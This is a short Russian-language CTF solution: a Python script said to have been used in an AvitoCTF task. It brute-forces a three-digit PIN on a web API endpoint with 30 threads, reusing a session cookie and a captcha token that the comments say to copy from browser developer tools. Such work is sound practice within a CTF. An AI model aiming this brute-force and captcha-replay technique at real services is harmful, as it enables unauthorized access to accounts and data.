Данный скрипт был использован в CTF задании c "AvitoCTF":
```python
  import requests      # Выполнение HTTP-запросов к веб-серверам
  import json          # Работа с JSON-данными
  import time          # Работа со временем и задержками
  from concurrent.futures import ThreadPoolExecutor, as_completed      # Параллельное/многопоточное выполнение задач 
  
  url = "https://sopromed-46hefnb3.avitoctf.ru/api/teacher/tests/1/answers"
  
  cookies = {
      "sopromed.sid": "MTc4NDQ2NTc0NnxEWDhFQVFMX2dBQUJFQUVRQUFBYV80QUFBUVp6ZEhKcGJtY01CUUFEZFdsa0EybHVkQVFDQUFJPXxyuQNmujcJBAzuxv1f4t_UXNgzkIHutpyZ8iIg3v6SAg=="      # сессионный cookie/token
  }
  
  headers = {
      "Content-Type": "application/json",                                                # Указывает серверу, что тело запроса содержит данные в формате JSON
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",      # Идентифицирует клиентское приложение (браузер) и его окружение
      "Origin": "https://sopromed-46hefnb3.avitoctf.ru",                                 # Указывает источник (протокол + домен), с которого отправляется запрос
      "Referer": "https://sopromed-46hefnb3.avitoctf.ru/teacher/tests/1/answers"         # Указывает URL страницы, с которой перешли на текущий запрос
  }
  
  # ВСТАВЬТЕ СВЕЖИЙ ТОКЕН СЮДА!
  # Как получить: 
  # 1. Откройте страницу в браузере
  # 2. Пройдите капчу
  # 3. F12 -> Network -> найдите запрос answers -> Payload -> скопируйте captcha
  CAPTCHA_TOKEN = "0cAFcWeA5aWloOILxT3JQLISIwsaHrXOv_dn-J_kKDj5LR5bqrliQzDZwsiHXgDYzRgobhQdPmw89YLCXJutFT4y7hNg2k5mFggpl22LZ_BIcRk_bySrCXauUzfgZsXd4AOkFtOOuwhNaqvIlYCBRFrmH5tmQWrIZU6vmDEQ5c64S1lPR9X8C_wCzwg5hy1yL2-xIJJLMZxfuOv5WCjq_Zjh7BUuFeI8VS_MttSIOc5IdGy0czqDOEHItPNRv496ka9LPebymGq9i2p39Figry9KMY0zau_Dk2-AfNvbIHIOqHAHDK4RD4pY4yucrnDVv5k8miPNKD6adVQm2d6OgF5CIf1oB4Opy6bb3XrMU4fZALfov3dOI8w-UMZ-sFm-EDHkcE0GXRZSedsVmrA6YAr48VJvepVFGuCJtiLVMlNOFT4tGqajNwgRo5gFWQiRCAOztp0aGHRE2qPHJufFsnBYrPWJ6YyzXVBieQPOa7MNS3IRsVzZNjk0b6VJF0ifKjhhSpUTGcwLc94T7VNkTMrH-o1Swo86KDJCITlODYloidPf4Bp088NUCIRuTqZMlHHX5aEjUo3-KMQEidvUQqEZRDwkIs7xOpAzqu54Z2UfppOAFbylO1Mdocn0BGOLRjm90nmTJORKbN9YKaA-ktw7s6dIxYPVfm3XxwzZl5hIChWu_2-Bspr1W91RyAR4n7s9P0mH9WPwmXRUrJ18m4JF0vVMkR2ZVOufqFbOGTCUEMi8aMWKQwR3qSloDr112u7zplfvx6L70-w1y9fBTBUdhqF2YI2YMu_2LU-P-k8N_7RSyv4hm6H3s41LK8emAmKB-Qp_W6-Us8LSz71L0HKZh1h8oul7TJdPnqJKMcMaB6IUbg75j_1AjKIippd7tdUI1v4f2qG7r6yPlRO4h3G1M_0S_kXlTOJDFMPP3Lop0cfI61utZWOKpDQFDa0KyGng2ubMZXOquLouTQkcm0vRF0kvFB_SDFMo9a9YX0vYxRBeVOIMT2h-N4Z5NlWk1DBmIJOI3iEeEM-V7aHPNd7GcpDeOQuytQqPnoRFgD7BjEQZCPnwUn3gKbQdO9OaW9eA-hI8WB8HuPww-wVxX0P3pq2DHYbe4MNueuex9DoJ0Lryzn9ytbdlhUj5GAqhI3i6MGHpfeKDvZ-XQ-b2uzavQQF6xaCN8H8fpIIPQgalhThsqsQkSjpOjsMpg4TfGu8vVgFVKyFqiwDQdmNnSHp8vHl60LTQeNghqQ7_Sh30Z4y37zqlnJr6MK9-cWeDzSJh8Le4RvorEVXBSAt-l4AKhdzuUQde-iDYQAip6NkErwHkBsgz5FF_YYw3XfrMrchV1qBuc3Fn9Ft8rdMa7cGBF-K2KLJzLfJ495n0ou6M0arb5Dv6II2xu-Lb2W4F0wHH3Lusc3_SIz7d0b1HS7JEZ3e3JcLdoZb6dgyTPBUWvkOAbc-l4ts2C6nY79DPr2vANSOkQGTogrx34rgvY4sgs9VYYPWjdFmNx1QbVyEPDBa9NTBpZ2ENVL6E3BzYtXONb3gOLPLwQ8RI3JK1knopaWESbp_hNqHA6BVcNmO2iJUNxh50ZvJ5j34EJRUw0Jg-svPaQhbHoWHIle6viD25xTGXbsFcNzAOOmP-5Yh1xHQKuGRhJbXJzXsdht-Kv18BEF6ZbNE-CrNo8mDnRUfj2a1_cJjy1iUVPUz_glVU8Qh-xeUI8hWTEXFj_X2s-2UvhDNhUUDq2D8PfwcWjwzfe_bd9tVEj6bRe7-pB208G1oFsyGWIBLVHlSv2xnPt5vGL_zpYgzWVU0aMP7MA4ZP7SzLmLZI6Ms2Np-cvNIEgaLgpNeUVeYcIukYutwX7FqC_fvGGW4_eGy0o5YVoVv6fspfXa1ZKR8-c5jkF8KLETg48reAbATGH1SyKyYXOjSNrqSLPOuL3YXONrebbaJckw-HnPMs-wpCrkPUjTZY35dhfOvqU_lqjSADnq-qgnTFEAhUCXbTQq5MNbtYwFYWBSPS0ZE6GZ3-1Y1ITkSiAxpvVbgFYRPhMiZQXv9O4d0Z4CCMPdkSqJ9HfKTEbiWWBibSOwjBpFzOFhqwLdhzcLVBMb2Tp22-Dtevyafk38jAara1wus4CtfIm98zOt1ydzlQtjsV0X5Ax9Cof9GH8Ypj-LuZuiIgHNlv88n6Bpy_OwXqiHqGrucD2TecXH1H3notWYErMCJ6S1BbWnmqaBMA7bzsI7xus82TVjwI6f35QbikSZlhdrPycJFUkQ-kd-xQpEpC8DmjzeB6koqnFb3k_vDp0zNdSn4rFcQ0ViolgPT1o8T1Ej"
  
  # Проверка PIN-кода путем отправки запроса на сервер
  def check_pin(pin):
      payload = {
          "captcha": CAPTCHA_TOKEN,
          "token": pin
      }
      
      try:
          response = requests.post(url, json=payload, cookies=cookies, headers=headers, timeout=3)
          
          # Успех!
          if response.status_code in [200, 201, 202]:
              return pin, response.text, True
          
          # Если ошибка про капчу - токен протух
          if response.status_code == 400:
              try:
                  error = response.json()
                  if "captcha" in str(error).lower():
                      return pin, "CAPTCHA_EXPIRED", False
              except:
                  pass
              
          return pin, None, False
      except Exception as e:
          return pin, str(e), False
  
  print("Начинаем брут PIN-кода (000-999)...")
  print("У вас есть ~1-2 минуты до просрочки токена!")
  print()
  
  start_time = time.time()      # Запись времени начала операции
  found = False                 # Флаг для отслеживания, найден ли искомый результат
  
  # Многопоточность для скорости
  with ThreadPoolExecutor(max_workers=30) as executor:                                # Создается пул из 30 параллельных потоков
      futures = {executor.submit(check_pin, f"{i:03d}"): i for i in range(1000)}      # Для каждого числа от 0 до 999: 1.Форматируется в 3-значный PIN (000, 001, ..., 999), 2.Запускается функция check_pin() в отдельном потоке, 3.Результат (future) сохраняется в словаре с индексом PIN
      
      for future in as_completed(futures):              # Обработка завершенных задач
          pin, response, success = future.result()
  
          # Обработка успешного результата
          if success:
              print(f"\nНАЙДЕН PIN: {pin}")
              print(f" Ответ: {response}")
              
              try:
                  data = json.loads(response)
                  print(f" Данные: {json.dumps(data, indent=2, ensure_ascii=False)}")
              except:
                  pass
              found = True
              break
  
          # Обработка истекшей капчи
          if response == "CAPTCHA_EXPIRED":
              print("\n ТОКЕН КАПЧИ ПРОСРОЧЕН")
              print(" Пройдите капчу заново и обновите CAPTCHA_TOKEN")
              break
  
          # Логирование
          if pin and int(pin) % 100 == 0:
              elapsed = time.time() - start_time
              print(f" Проверено: {pin} (прошло {elapsed:.1f} сек)")
  
  if not found:
      print("\n PIN не найден.")
  
  print(f"\n Время: {time.time() - start_time:.1f} сек")
```
